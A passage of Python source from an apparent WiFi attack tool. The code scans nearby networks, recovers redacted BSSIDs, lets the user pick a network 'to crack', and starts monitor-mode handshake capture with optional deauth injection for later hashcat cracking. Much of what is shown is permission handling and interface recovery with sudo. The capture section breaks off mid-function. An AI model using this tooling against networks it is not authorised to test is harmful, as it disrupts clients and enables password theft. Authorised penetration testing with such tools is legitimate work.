        # no Location Services entry is created (issue #11). Keep a strong
        # reference to the delegate so it is not garbage-collected mid-request.
        location_manager = CoreLocation.CLLocationManager.alloc().init()
        self._location_delegate = _AirJackLocationDelegate.alloc().init()
        location_manager.setDelegate_(self._location_delegate)

        # Check if location services are enabled
        if not location_manager.locationServicesEnabled():
            self.log.error("Location services are disabled. Please enable them and try again.")
            self.log.error("Go to: System Settings > Privacy & Security > Location Services")
            return False

        # Check current authorization status before requesting
        current_status = location_manager.authorizationStatus()
        self.log.debug(f"Current authorization status: {current_status}")

        # Handle None case early (can happen on some macOS versions)
        if current_status is None:
            self.log.warning("Unable to determine current authorization status (returned None)")
            self.log.warning("This may indicate a macOS system issue. Proceeding with authorization request...")
            # Don't return False here, continue with the request
        elif current_status in [3, 4]:  # 3 = always, 4 = when in use
            # Authorized is all we need: it de-randomizes CoreWLAN SSIDs. BSSIDs
            # (redacted on macOS 15+/26) are recovered separately via monitor
            # mode in scan_networks, so we no longer gate on a BSSID pre-check.
            self.log.info(f"Location Services authorized (status {current_status}).")
            self._note_bssid_source()
            return True
        elif current_status == 2:  # denied
            if self._is_macos_15_plus():
                self.log.warning("Location Services previously denied; continuing with "
                                 "monitor-mode BSSID recovery (SSID names may be randomized).")
                self.log.warning("For accurate SSID names: System Settings > Privacy & "
                                 "Security > Location Services.")
                self._note_bssid_source()
                return True
            self.log.error("Location services access was previously denied.")
            self.log.error("Please enable it in: System Settings > Privacy & Security > Location Services")
            self.log.error("Look for your terminal app (Terminal, iTerm2, etc.) and enable it.")
            return False
        elif current_status == 1:  # restricted
            self.log.error("Location services access is restricted (possibly by parental controls).")
            return False

        # Not-yet-decided (status 0/None): request authorization. The authorized
        # (3/4) and denied (2) cases already returned above.
        self.log.info("Requesting authorization for location services (required for WiFi scanning)...")
        self.log.info("A permission popup should appear. If it doesn't appear within 10 seconds:")
        self.log.info("1. Check System Settings > Privacy & Security > Location Services")
        self.log.info("2. Look for your terminal app and ensure it's enabled")
        self.log.info("3. On macOS 15+, you may need to manually add your terminal app to Location Services")
        location_manager.requestWhenInUseAuthorization()

        # Wait for location services to be authorized
        max_wait = self.args.auth_timeout if self.args.auth_timeout is not None else 60
        for i in range(max_wait):
            authorization_status = location_manager.authorizationStatus()
            self.log.debug(f"Loop {i}: authorization_status = {authorization_status}")

            # Handle None case (can happen on some macOS versions)
            if authorization_status is None:
                self.log.warning("Authorization status returned None, attempting to continue...")
                # Try one more time after a short delay
                sleep(2)
                authorization_status = location_manager.authorizationStatus()
                if authorization_status is None:
                    self.log.error("Cannot determine authorization status. Please check:")
                    self.log.error("1. System Settings > Privacy & Security > Location Services")
                    self.log.error("2. Ensure your terminal app (Terminal/iTerm2) has Location Services enabled")
                    self.log.error("3. Try running from a different terminal or with different permissions")
                    return False

            # 0 = not determined, 1 = restricted, 2 = denied, 3 = authorized always, 4 = authorized when in use
            if authorization_status in [3, 4]:
                self.log.info("Location Services authorized, continuing...")
                self._note_bssid_source()
                return True


            # Denied during wait: on macOS 15+/26 we can still recover BSSIDs via
            # monitor mode, so proceed — only the SSID names may be randomized.
            if authorization_status == 2:
                if self._is_macos_15_plus():
                    self.log.warning("Location denied; continuing with monitor-mode BSSID "
                                     "recovery (SSID names may be randomized).")
                    self._note_bssid_source()
                    return True
                self.log.error("Location services access was denied during authorization request.")
                self.log.error("Please enable it in: System Settings > Privacy & Security > Location Services")
                return False

            if i == max_wait - 1:
                # Timeout reached with no decision. On macOS 15+/26 this is not
                # fatal: BSSIDs come from monitor mode regardless, and CoreWLAN
                # still returns usable (if possibly randomized) SSIDs.
                if self._is_macos_15_plus():
                    self.log.warning("No Location Services decision within timeout — "
                                     "continuing. BSSIDs will be recovered via monitor "
                                     "mode; SSID names may be approximate.")
                    self._note_bssid_source()
                    return True
                self.log.error("Authorization timeout - Location Services are not working properly.")
                self.log.error("Open System Settings > Privacy & Security > Location Services, "
                               "enable it, then re-run.")
                self.log.error(f"Final authorization status: {authorization_status}")
                return False

            # Service the run loop for ~1s instead of a blind sleep(). This is
            # what lets CoreLocation present the prompt and deliver the delegate
            # callback; a plain sleep() would starve the run loop and the prompt
            # would never appear (issue #11).
            NSRunLoop.currentRunLoop().runUntilDate_(
                NSDate.dateWithTimeIntervalSinceNow_(1.0)
            )
            if i % 5 == 0 and i > 0:
                self.log.info(f"Waiting for authorization... ({i}/{max_wait}s)")

        return False

    def disconnect_from_network(self) -> Tuple[bool, Optional[str]]:
        """Disconnect from current WiFi network.

        Returns:
            Tuple[bool, Optional[str]]: (success, current_ssid)
                - success: True if disconnected successfully
                - current_ssid: Name of the network we were connected to (None if not connected)
        """
        try:
            # Get current SSID before disconnecting
            current_ssid = self.cwlan_interface.ssid()

            if current_ssid:
                self.log.info(f"Disconnecting from '{current_ssid}'...")
            else:
                self.log.info("Not currently connected to any network")
                return True, None

            # Disassociate from current network
            self.cwlan_interface.disassociate()

            # Wait a moment for disconnection to complete
            sleep(1)

            # Verify disconnection
            new_ssid = self.cwlan_interface.ssid()
            if new_ssid is None:
                self.log.info("Successfully disconnected")
                return True, current_ssid
            else:
                self.log.warning(f"Still connected to '{new_ssid}'")
                return False, current_ssid

        except Exception as e:
            self.log.error(f"Error disconnecting: {e}")
            return False, None

    def _recover_wedged_interface(self) -> bool:
        """Try to bring the Wi-Fi card back from a stuck RFMON/wedged state.

        On macOS 15+/26 a monitor-mode session can leave the interface wedged so
        that CoreWLAN scans return nothing. A power cycle clears a soft wedge; a
        stuck airportd needs a daemon restart (root). Returns True if at least
        one recovery action ran, so the caller knows a rescan is worth trying.

        Root steps run only when sudo is already available without an
        interactive prompt, or the user agrees to authenticate when asked —
        otherwise we fall back to the power cycle alone and never block startup.
        """
        iface = self.resolve_interface() or "en0"
        is_root = hasattr(os, "geteuid") and os.geteuid() == 0
        acted = False

        # 1) Power-cycle Wi-Fi — needs no root and usually clears a soft wedge.
        try:
            self.log.info(f"Power-cycling Wi-Fi on {iface}...")
            subprocess.run(["networksetup", "-setairportpower", iface, "off"],
                           capture_output=True, timeout=10)
            sleep(2)
            subprocess.run(["networksetup", "-setairportpower", iface, "on"],
                           capture_output=True, timeout=10)
            sleep(3)
            acted = True
        except Exception as e:
            self.log.debug(f"Power cycle failed: {e}")

        # 2) Stronger steps (clear the monitor mediaopt flag, restart airportd)
        # need root. Use cached sudo silently; only prompt if the user agrees.
        have_sudo = is_root
        if not is_root:
            try:
                if subprocess.run(["sudo", "-n", "true"],
                                  capture_output=True).returncode == 0:
                    have_sudo = True
                else:
                    self.log.info("Deeper recovery (airportd restart) needs sudo.")
                    have_sudo = subprocess.run(["sudo", "-v"]).returncode == 0
            except Exception:
                have_sudo = False

        if have_sudo:
            prefix = [] if is_root else ["sudo", "-n"]
            try:
                # Harmless if the flag was never set; needs root either way.
                subprocess.run(prefix + ["ifconfig", iface, "-mediaopt", "monitor"],
                               capture_output=True, timeout=10)
                subprocess.run(prefix + ["killall", "airportd"],
                               capture_output=True, timeout=10)
                sleep(4)  # give launchd time to respawn airportd
                subprocess.run(["networksetup", "-setairportpower", iface, "on"],
                               capture_output=True, timeout=10)
                sleep(3)
                acted = True
            except Exception as e:
                self.log.debug(f"airportd restart failed: {e}")

        if not acted:
            self.log.warning("Could not run any recovery step automatically.")
        return acted

    def reconnect_to_network(self, ssid: str) -> bool:
        """Reconnect to a specific WiFi network after capture.

        Retries up to 3 times with increasing delays because macOS needs several
        seconds to release the interface from RFMON mode after AirSnare exits.
        Falls back to networksetup if CoreWLAN association keeps returning -3900.

        Args:
            ssid: Network name to reconnect to

        Returns:
            bool: True if reconnection successful, False otherwise
        """
        if not ssid:
            return False

        max_retries = 3
        for attempt in range(max_retries):
            # Delays: 5 s, 8 s, 11 s — gives macOS time to exit RFMON on each retry.
            delay = 5 + attempt * 3
            if attempt == 0:
                self.log.info(f"Waiting {delay}s for interface to leave RFMON mode...")
            else:
                self.log.info(f"Reconnect attempt {attempt + 1}/{max_retries} (waiting {delay}s)...")
            sleep(delay)

            try:
                self.log.info(f"Attempting to reconnect to '{ssid}'...")

                scan_results, error = self.cwlan_interface.scanForNetworksWithName_error_(ssid, None)
                if error:
                    self.log.warning(f"Scan error on attempt {attempt + 1}: {error}")
                    continue

                if not scan_results or len(scan_results) == 0:
                    self.log.warning(f"Network '{ssid}' not in range on attempt {attempt + 1}")
                    continue

                target_network = None
                for network in scan_results:
                    target_network = network
                    break

                if not target_network:
                    continue

                # macOS uses Keychain credentials automatically when password=None.
                success, error = self.cwlan_interface.associateToNetwork_password_error_(
                    target_network, None, None
                )
                if error:
                    self.log.warning(f"Association failed on attempt {attempt + 1}: {error}")
                    continue

                self.log.info(f"Successfully reconnected to '{ssid}'")
                return True

            except Exception as e:
                self.log.warning(f"Reconnect attempt {attempt + 1} exception: {e}")
                continue

        # All CoreWLAN attempts failed.
        # Persistent -3900 errors mean the interface is still in RFMON or stuck
        # in a transitional state.  Power-cycle WiFi to force it back to managed
        # mode before trying to associate.
        iface = self.resolve_interface() or "en0"
        self.log.info("Attempting automatic monitor-mode exit via WiFi power cycle...")
        try:
            # Remove the monitor-mode mediaopt flag (harmless if not set; needs root)
            subprocess.run(["ifconfig", iface, "-mediaopt", "monitor"],
                           capture_output=True, timeout=5)
            subprocess.run(["networksetup", "-setairportpower", iface, "off"],
                           capture_output=True, timeout=10)
            sleep(2)
            subprocess.run(["networksetup", "-setairportpower", iface, "on"],
                           capture_output=True, timeout=10)
            sleep(3)
            self.log.info("WiFi power cycle complete — retrying connection...")
        except Exception as e:
            self.log.warning(f"Power cycle failed: {e}")

        # networksetup fallback — talks to the Wi-Fi daemon directly, bypasses
        # CoreWLAN's -3900 state.
        self.log.warning("Trying networksetup to associate...")
        try:
            result = subprocess.run(
                ["networksetup", "-setairportnetwork", iface, ssid],
                capture_output=True, text=True, timeout=15
            )
            if result.returncode == 0 and "Failed" not in result.stdout:
                self.log.info(f"Reconnected to '{ssid}' via networksetup")
                return True
            self.log.warning(f"networksetup failed: {result.stdout or result.stderr}")
        except Exception as e:
            self.log.warning(f"networksetup fallback exception: {e}")

        # Last resort: restart airportd.  After RFMON the WiFi daemon can get
        # stuck in a state where even airport/networksetup can't scan or
        # associate — restarting it clears that state completely.
        # sudo -n uses the credential cache from the earlier sudo -v call.
        self.log.info("Restarting WiFi daemon (airportd) to clear RFMON state...")
        try:
            subprocess.run(["sudo", "-n", "killall", "airportd"],
                           capture_output=True, timeout=5)
            sleep(4)  # airportd takes a moment to restart
            subprocess.run(["networksetup", "-setairportpower", iface, "on"],
                           capture_output=True, timeout=10)
            sleep(3)
            result = subprocess.run(
                ["networksetup", "-setairportnetwork", iface, ssid],
                capture_output=True, text=True, timeout=15
            )
            if result.returncode == 0 and "Failed" not in result.stdout:
                self.log.info(f"Reconnected to '{ssid}' after daemon restart")
                return True
            self.log.warning(f"Post-restart connect failed: {result.stdout or result.stderr}")
        except Exception as e:
            self.log.warning(f"airportd restart failed: {e}")

        self.log.warning(f"Could not reconnect to '{ssid}'. Please reconnect manually.")
        self.log.warning(f"  sudo networksetup -setairportnetwork {iface} \"{ssid}\"")
        return False

    def colorize_rssi(self, rssi: int) -> str:
        """Colorize RSSI values based on signal strength.
        
        Args:
            rssi: Signal strength in dBm
            
        Returns:
            str: Colorized RSSI string
        """
        if rssi is None:
            return "-"
        if rssi > -60:
            # Green for strong signal
            return f"\033[92m{rssi}\033[0m"
        elif rssi > -80:
            # Yellow for moderate signal
            return f"\033[93m{rssi}\033[0m"
        else:
            # Red for weak signal
            return f"\033[91m{rssi}\033[0m"

    def _rssi_rich_markup(self, rssi) -> str:
        """RSSI colored with rich markup (same thresholds as colorize_rssi)."""
        if rssi is None:
            return "-"
        if rssi > -60:
            return f"[green]{rssi}[/]"
        elif rssi > -80:
            return f"[yellow]{rssi}[/]"
        return f"[red]{rssi}[/]"

    def _load_vendor_db(self) -> dict:
        """Load and cache the OUI->vendor map from oui-vendors.json (repo-local).

        The file maps 24-bit OUIs ("XX:XX:XX" -> vendor) at the top level, with
        finer 28-/36-bit sub-block owners under "_prefixes" keyed by uppercase
        hex nibbles. Returns an empty dict if the file is missing or unreadable,
        so vendor display degrades gracefully to a blank column.
        """
        if self._vendor_db is not None:
            return self._vendor_db
        path = join(BASE_DIR, 'oui-vendors.json')
        try:
            with open(path, 'r', encoding='utf-8') as f:
                self._vendor_db = json.load(f)
        except Exception as e:
            self.log.debug(f"Vendor DB unavailable ({path}): {e}")
            self._vendor_db = {}
        return self._vendor_db

    def _lookup_vendor(self, bssid) -> str:
        """Resolve a BSSID/MAC to its vendor, longest registered prefix first.

        Tries the 36-bit (9 nibbles) and 28-bit (7 nibbles) sub-block tables
        before falling back to the 24-bit OUI, matching how the IEEE registers
        MA-S/MA-M/MA-L blocks. Returns "" when nothing matches.
        """
        if not bssid:
            return ""
        db = self._load_vendor_db()
        if not db:
            return ""
        hexs = re.sub(r'[^0-9A-Fa-f]', '', str(bssid)).upper()
        if len(hexs) < 6:
            return ""
        prefixes = db.get("_prefixes", {})
        for width in (9, 7):
            if len(hexs) >= width:
                vendor = prefixes.get(hexs[:width])
                if vendor:
                    return vendor
        return db.get(f"{hexs[0:2]}:{hexs[2:4]}:{hexs[4:6]}", "")

    @staticmethod
    def _shorten(text: str, limit: int = 22) -> str:
        """Trim a vendor name for table display without breaking layout."""
        text = text or ""
        return text if len(text) <= limit else text[:limit - 1] + "…"

    def _print_network_table(self) -> None:
        """Render the (already sorted) scanned networks.

        Uses a rich table with a WPA3 column when rich is available, otherwise
        falls back to the plain PrettyTable with ANSI-colored RSSI.
        """
        if self.console is not None:
            rt = RichTable(title="Available Networks", header_style="bold cyan")
            for col in ("#", "Name", "BSSID", "Vendor", "RSSI", "Ch", "Security", "WPA3"):
                rt.add_column(col)
            for i, n in enumerate(self.networks):
                rt.add_row(
                    str(i + 1), str(n['ssid']), str(n['bssid']),
                    self._shorten(self._lookup_vendor(n['bssid'])),
                    self._rssi_rich_markup(n['rssi']),
                    str(n['channel_number']), str(n['security']),
                    "[green]✓[/]" if n.get('is_wpa3') else "[dim]—[/]",
                )
            self.console.print(rt)
        else:
            table = PrettyTable(['Number', 'Name', 'BSSID', 'Vendor', 'RSSI', 'Channel', 'Security', 'WPA3'])
            for i, n in enumerate(self.networks):
                table.add_row([
                    i + 1, n['ssid'], n['bssid'],
                    self._shorten(self._lookup_vendor(n['bssid'])),
                    self.colorize_rssi(n['rssi']),
                    n['channel_number'], n['security'],
                    '✓' if n.get('is_wpa3') else '-',
                ])
            print("\n" + str(table))

    def _scan_networks_linux(self) -> bool:
        """Linux scan path: populate self.networks via the iw backend.

        Mirrors the macOS path's post-processing (sort by RSSI, render the
        selection table, flag a genuinely empty scan) so the shared run() flow
        and selection UI are unchanged.
        """
        from wifi_linux import LinuxWiFiError

        iface = self.resolve_interface()
        if not iface:
            self.log.error("No wireless interface found.")
            self.scan_found_nothing = True
            return False
        # A previous capture that crashed or was killed can leave the card in
        # monitor mode, which makes `iw scan` fail. Recover it first.
        self.linux_wifi.recover_interface(iface)
        self.log.info(f"Scanning for networks on {iface}...")
        self.scan_found_nothing = False
        self.networks = []

        try:
            self.networks = self.linux_wifi.scan(iface)
        except LinuxWiFiError as e:
            self.log.error(f"Scan failed: {e}")
            return False
        except Exception as e:  # noqa: BLE001 - surface unexpected backend errors
            self.log.error(f"Unexpected error during scan: {e}")
            return False

        # Drop entries without a usable BSSID (capture needs it). iw always
        # reports a BSSID, so this is just belt-and-braces.
        self.networks = [n for n in self.networks if n.get("bssid")]

        if not self.networks:
            self.log.error("No networks found.")
            self.scan_found_nothing = True
            return False

        self.networks = sorted(
            self.networks,
            key=lambda x: x["rssi"] if x["rssi"] is not None else -999,
            reverse=True,
        )
        self._print_network_table()
        return True

    def scan_networks(self) -> bool:
        """Scan for WiFi networks and display them.

        Returns:
            bool: True if successful, False otherwise
        """
        if not self.is_macos:
            return self._scan_networks_linux()

        # Make sure the CoreWLAN scan runs on the selected interface, not just
        # the system default — this is what lets -i / the interactive choice
        # take effect for scanning on a multi-adapter machine.
        self._bind_cwlan_interface(self.resolve_interface())

        self.log.info("Scanning for networks...")

        # Reset each scan: set True only when the scan actually completed and
        # found zero networks (the signal that the card may be wedged). User
        # cancellations and the "interface busy / declined" paths must NOT set
        # it, so startup recovery does not tear down a working connection.
        self.scan_found_nothing = False

        # Scan for networks
        try:
            scan_results, error = self.cwlan_interface.scanForNetworksWithName_error_(None, None)
            if error:
                error_str = str(error)

                # Check for "Resource busy" error (NSPOSIXErrorDomain Code=16)
                if "Code=16" in error_str or "Resource busy" in error_str:
                    self.log.warning("WiFi interface is busy (likely connected to a network)")

                    # Get current SSID
                    current_ssid = self.cwlan_interface.ssid()
                    if current_ssid:
                        self.log.warning(f"Currently connected to: '{current_ssid}'")

                    # Ask user if they want to disconnect
                    print("\n" + "="*70)
                    print("⚠️  WiFi Interface Busy")
                    print("="*70)
                    print("\nThe WiFi interface is currently in use.")
                    if current_ssid:
                        print(f"Connected to: {current_ssid}")
                    print("\nTo scan for networks, we need to disconnect temporarily.")
                    print("You can reconnect after the scan completes.")
                    print("\nDisconnect and continue? [y/N]: ", end="", flush=True)

                    try:
                        user_input = input().strip().lower()
                    except (KeyboardInterrupt, EOFError):
                        print("\nAborted by user")
                        return False

                    if user_input == 'y':
                        # Disconnect from network
                        success, saved_ssid = self.disconnect_from_network()
                        if not success:
                            self.log.error("Failed to disconnect from network")
                            return False

                        # Store the SSID for later reconnection
                        self.saved_ssid = saved_ssid

                        # Wait longer for interface to become free (macOS needs time to release the interface)
                        self.log.info("Waiting for interface to become available...")
                        sleep(5)

                        # Try scanning with retries
                        max_retries = 3
                        scan_results = None
                        error = None

                        for retry in range(max_retries):
                            if retry > 0:
                                self.log.info(f"Retry {retry}/{max_retries-1}...")
                                sleep(3)

                            scan_results, error = self.cwlan_interface.scanForNetworksWithName_error_(None, None)

                            if error:
                                error_str = str(error)
                                if "Code=16" in error_str or "Resource busy" in error_str:
                                    # Still busy, try again
                                    if retry < max_retries - 1:
                                        continue
                                    else:
                                        self.log.error("Interface still busy after disconnect and retries")
                                        self.log.error("This may be a macOS system issue.")
                                        self.log.error("\nWorkaround:")
                                        self.log.error("1. Manually turn off WiFi in System Settings")
                                        self.log.error("2. Wait 5 seconds")
                                        self.log.error("3. Turn WiFi back on")
                                        self.log.error("4. Run this tool again")
                                        return False
                                else:
                                    # Different error
                                    self.log.error(f"Error scanning after disconnect: {error}")
                                    return False
                            else:
                                # Success!
                                break

                        if error:
                            return False
                    else:
                        self.log.info("Scan cancelled by user")
                        print("\nAlternatives:")
                        print("1. Manually disconnect from WiFi in System Settings")
                        print("2. Use 'networksetup -setairportpower <interface> off' to disable WiFi")
                        print("3. Run this tool when not connected to any network")
                        return False
                else:
                    # Different error
                    self.log.error(f"Error scanning for networks: {error}")
                    return False
        except Exception as e:
            self.log.error(f"Exception during network scan: {e}")
            return False

        # Parse scan results
        self.networks = []

        if scan_results is not None and len(scan_results) > 0:
            for result in scan_results:
                try:
                    # Store relevant network information
                    security_match = re.search(r'security=(.*?)(,|$)', str(result))
                    security = security_match.group(1) if security_match else "Unknown"

                    # BSSID may be None on macOS 15+/26 (CoreWLAN redaction);
                    # keep the entry and recover the BSSID via monitor mode
                    # after the scan instead of dropping it here.
                    bssid = result.bssid()

                    # wlanChannel() returns a CWChannel object; channelNumber() extracts
                    # the integer. result.channel() is deprecated and returns a CWChannel
                    # object (not an int) on macOS 14+, which breaks PrettyTable display.
                    cw_channel = result.wlanChannel()
                    network_info = {
                        'ssid': result.ssid() or "<hidden>",
                        'bssid': bssid,
                        'rssi': result.rssiValue(),
                        'channel_object': cw_channel,
                        'channel_number': cw_channel.channelNumber() if cw_channel else '-',
                        'security': security,
                        'is_wpa3': 'wpa3' in security.lower(),
                    }
                    self.networks.append(network_info)
                except Exception as e:
                    self.log.warning(f"Error parsing network: {e}")
                    continue

            # Recover BSSIDs that CoreWLAN redacted to None (macOS 15+/26).
            missing = [n for n in self.networks if not n['bssid']]
            if missing and self._is_macos_15_plus():
                self.log.info(f"{len(missing)}/{len(self.networks)} network(s) have no "
                              "BSSID (macOS redaction); recovering via monitor mode...")
                chans = sorted({n['channel_number'] for n in self.networks
                                if isinstance(n['channel_number'], int)})
                recovered = self._recover_bssids_via_monitor(chans)
                if recovered:
                    self._merge_recovered_bssids(recovered)

            # Drop entries whose BSSID could not be resolved — capture needs it.
            unresolved = [n for n in self.networks if not n['bssid']]
            if unresolved:
                self.log.warning(f"{len(unresolved)} network(s) had no obtainable BSSID "
                                 "and were hidden from the list.")
                self.networks = [n for n in self.networks if n['bssid']]

            if not self.networks:
                self.log.error("No networks with a usable BSSID were found.")
                if self._is_macos_15_plus():
                    self.log.error("Monitor-mode recovery returned nothing — make sure "
                                   "Wi-Fi is on, then re-run (it needs sudo).")
                self.scan_found_nothing = True
                return False

            # Sort by RSSI descending; guard against None (some entries return None
            # for rssiValue() when the scan result is partially formed).
            self.networks = sorted(
                self.networks,
                key=lambda x: x['rssi'] if x['rssi'] is not None else -999,
                reverse=True
            )

            # Render the sorted networks (rich table or PrettyTable fallback).
            self._print_network_table()
            return True
        else:
            self.log.error("No networks found or an error occurred.")
            self.scan_found_nothing = True
            return False
    
    def select_network(self) -> int:
        """Let user select a network to crack.

        Returns:
            int: Index of selected network, -1 if canceled, -2 if retry requested
        """
        if not self.networks:
            self.log.error("No networks available to select.")
            return -1

        try:
            # BSSID selection takes precedence over the index: the index is
            # just the AP's position in the RSSI-sorted list and so changes
            # between scans, which makes -n unreliable for scripting/repeats.
            # A BSSID always points at the same AP.
            if getattr(self.args, 'bssid', None):
                target = self.args.bssid.strip().lower()
                for i, n in enumerate(self.networks):
                    if (n.get('bssid') or '').lower() == target:
                        return i
                self.log.error(f"BSSID {self.args.bssid} not found among the "
                               f"{len(self.networks)} scanned networks.")
                self.log.error("Scanned BSSIDs: "
                               + ", ".join(n['bssid'] for n in self.networks))
                return -1

            if self.args.network_index is not None:
                x = int(self.args.network_index) - 1
                if x < 0 or x >= len(self.networks):
                    self.log.error(f"Invalid network index: {x+1}. Must be between 1 and {len(self.networks)}")
                    return -1
            else:
                user_input = input('\nSelect a network (1-{}, r=rescan, q=quit): '.format(len(self.networks))).strip().lower()

                # Check for quit
                if user_input == 'q':
                    self.log.info("Operation canceled by user.")
                    return -1

                # Check for retry
                if user_input == 'r':
                    self.log.info("Rescanning for networks...")
                    return -2

                # Try to parse as number
                try:
                    x = int(user_input) - 1
                    if x < 0 or x >= len(self.networks):
                        self.log.error(f"Invalid selection. Must be between 1 and {len(self.networks)}")
                        return -1
                    return x
                except ValueError:
                    self.log.error("Invalid input. Enter a number (1-{}), 'r' to rescan, or 'q' to quit.".format(len(self.networks)))
                    return -1

            return x
        except (ValueError, EOFError, KeyboardInterrupt):
            self.log.error("\nInvalid input or interrupted.")
            return -1
    
    def _capture_progress(self):
        """Return a started-on-demand Progress for the live capture status, or None.

        With rich available this is a Progress showing a spinner, a counter
        description and elapsed time; the backend's output is printed through
        ``progress.console`` so it scrolls above the live line. Without rich it
        returns None and the caller falls back to plain print() — behaviour
        identical to before the rich UI was added. The caller owns the
        lifecycle (start/stop), so stop() is guaranteed from the capture
        teardown's finally block.
        """
        if self.console is not None:
            return Progress(
                SpinnerColumn(),
                TextColumn("[progress.description]{task.description}"),
                TimeElapsedColumn(),
                console=self.console,
                transient=True,   # erase the live line when capture ends
            )
        return None

    @staticmethod
    def _capture_status(clients_seen, deauth_sent: int, handshake_found: bool,
                        remaining: float = None) -> str:
        """Build the live status description for the capture progress line.

        When *remaining* seconds are given, show the time left against the
        chosen wait so the user sees the capture is actively counting down.
        """
        status = (f"Waiting for handshake — clients {len(clients_seen)} · "
                  f"deauth {deauth_sent} · handshake "
                  f"{'yes' if handshake_found else 'no'}")
        if remaining is not None and remaining > 0:
            r = int(remaining)
            if r >= 3600:
                left = f"{r // 3600}h{(r % 3600) // 60:02d}m"
            elif r >= 60:
                left = f"{r // 60}m{r % 60:02d}s"
            else:
                left = f"{r}s"
            status += f" · {left} left"
        return status

    def _terminate_capture_process(self, process) -> None:
        """Tear down the capture subprocess *and its whole process group*.

        The capture backend is launched as ``sudo <backend>`` with
        ``preexec_fn=os.setpgrp``, so ``sudo`` and the backend share one
        process group.  ``process.terminate()`` would only signal the ``sudo``
        wrapper and leave the backend orphaned with the Wi-Fi interface stuck
        in RFMON/monitor mode.  Killing the group (SIGTERM, then SIGKILL after
        a grace period) guarantees the backend is gone on every exit path.

        Idempotent and defensive: safe to call with ``None`` or on an
        already-exited process, and never raises.  This is invoked from a
        single ``finally`` block so termination happens no matter how the
        capture loop is left (normal EOF, timeout, Ctrl-C, SIGTERM, or any
        unexpected exception).
        """
        if process is None or process.poll() is not None:
            return

        def _killpg(sig: int) -> None:
            try:
                os.killpg(os.getpgid(process.pid), sig)
            except (ProcessLookupError, PermissionError):
                # ProcessLookupError: group already gone.
                # PermissionError: backend re-exec'd as root; fall back to
                # a best-effort non-interactive sudo kill of the group.
                try:
                    subprocess.run(
                        ['sudo', '-n', 'kill', f'-{sig}', f'-{os.getpgid(process.pid)}'],
                        capture_output=True, timeout=5,
                    )
                except Exception:
                    pass
            except Exception:
                pass

        _killpg(signal.SIGTERM)
        try:
            process.wait(timeout=5)
        except subprocess.TimeoutExpired:
            _killpg(signal.SIGKILL)
            try:
                process.wait(timeout=5)
            except Exception:
                pass
        except Exception:
            pass

    def _resolve_capture_timeout(self) -> int:
        """Return the capture wait time in seconds, asking the user if needed.

        Precedence: --wait / config (already resolved into self.capture_timeout)
        wins silently. Otherwise, on an interactive terminal, offer a short
        preset prompt defaulting to 10 minutes. When there is no TTY (piped or
        scripted run) fall back to the 10-minute default without prompting.
        """
        if self.capture_timeout is not None:
            return self.capture_timeout

        default_seconds = 600  # 10 minutes
        if not sys.stdin.isatty():
            self.capture_timeout = default_seconds
            return default_seconds

        print("\nHow long should we wait for a handshake?")
        print("  Presets: 10m (default)  3h  1d  2w  — or type your own (e.g. 45m, 2h)")
        try:
            raw = input("Wait time [10m]: ").strip()
        except (KeyboardInterrupt, EOFError):
            raw = ""

        if not raw:
            seconds = default_seconds
        else:
            seconds = parse_duration(raw)
            while seconds is None:
                try:
                    raw = input("Could not parse that. Try e.g. 10m, 3h, 1d, 2w [10m]: ").strip()
                except (KeyboardInterrupt, EOFError):
                    raw = ""
                if not raw:
                    seconds = default_seconds
                    break
                seconds = parse_duration(raw)

        self.capture_timeout = seconds
        self.log.info(f"Will wait up to {format_duration(seconds)} for a handshake.")
        return seconds

    def capture_network(self, bssid: str, channel) -> bool:
        """Capture a WPA/WPA2 handshake for the selected network.

        Lifecycle
        ---------
        1. Disassociate from current network (CoreWLAN) so the interface is free.
        2. Tune the interface to the target channel via CoreWLAN
           setWLANChannel_error_() — must happen *before* RFMON is activated
           because pcap_activate() takes over the interface.
        3. Build and launch the capture backend (AirSnare or zizzania) via sudo.
           AirSnare activates RFMON, optionally sends deauth frames, and writes
           captured frames to a pcap file.
        4. Stream AirSnare's stderr output (merged into stdout) in real-time
           through a daemon reader thread → queue to avoid blocking the timeout
           check (see _enqueue_output inner function).
        5. After AirSnare exits (handshake captured, Ctrl-C, or timeout), convert
           the pcap to hashcat-22000 format using hcxpcapngtool.

        AirSnare log-level note
        -----------------------
        AirSnare's default log level is ERROR (0 — only [!] messages).
        We always pass at least -v (INFO level, [+] messages) so "New client"
        and "^_^ Full handshake" events appear in the output stream.  With
        --verbose, -vvv is passed to also surface DEBUG-level deauth events.

        Args:
            bssid:   Target AP BSSID string (e.g. "AA:BB:CC:DD:EE:FF").
            channel: CWChannel object returned by CWNetwork.wlanChannel().
                     Used for CoreWLAN channel tuning and, when channelNumber()
                     is extractable, passed as -c <n> to AirSnare.

        Returns:
            True if a handshake was captured and converted successfully.
        """
        # Ask for / resolve the handshake wait time while we are still
        # associated and the terminal is calm — before RFMON takes over.
        capture_timeout_seconds = self._resolve_capture_timeout()

        clean_home = None   # temp HOME for airsnare passive mode; removed in finally
        try:
            if self.is_macos:
                # Step 1: Disassociate.  CoreWLAN requires the interface to be
                # disassociated before setWLANChannel_error_() can change the channel.
                self.cwlan_interface.disassociate()

                # Step 2: Set the channel. setWLANChannel:error: returns
                # (success: bool, error). Ignoring it means a failed channel tune
                # goes unnoticed and the capture silently runs on the wrong channel
                # until it times out 10 minutes later. Warn (don't abort): on some
                # adapters the channel is already correct and the call still reports
                # a soft failure.
                chan_ok, chan_err = self.cwlan_interface.setWLANChannel_error_(channel, None)
                if not chan_ok:
                    self.log.warning(
                        f"Could not tune interface to the target channel ({chan_err}); "
                        "capture may run on the wrong channel and time out."
                    )
            # On Linux the interface is put into monitor mode and tuned to the
            # target channel as part of launching the capture backend (Phase 2);
            # there is no CoreWLAN disassociate/channel step here.

            # Determine the network interface
            iface = self.resolve_interface()
            if not iface:
                self.log.error("No WiFi interface detected.")
                return False
            self.log.info(f"Using interface: {iface}")

            self.log.info(f"Initiating handshake capture on BSSID: {bssid}")

            if self.args.dry_run:
                self.log.info(f"DRY RUN: Would run {self.capture_tool} capture (skipped)")
                return True

            # Linux + built-in scapy backend: monitor-mode sniff (optionally
            # deauth) producing the pcap, then the shared hcxpcapngtool
            # conversion. The optional external backends (airsnare/zizzania)
            # fall through to the subprocess path below, which also works on
            # Linux when the user selects and has them installed.
            if not self.is_macos and self.capture_tool == 'scapy':
                ch = channel if isinstance(channel, int) else None
                print("\n" + "=" * 70)
                print("Capturing WPA Handshake (scapy / monitor mode)")
                print("=" * 70)
                if self.args.deauth:
                    print("\n✓ Deauth ENABLED — injecting deauth frames to force a "
                          "client re-handshake (authorised targets only).")
                else:
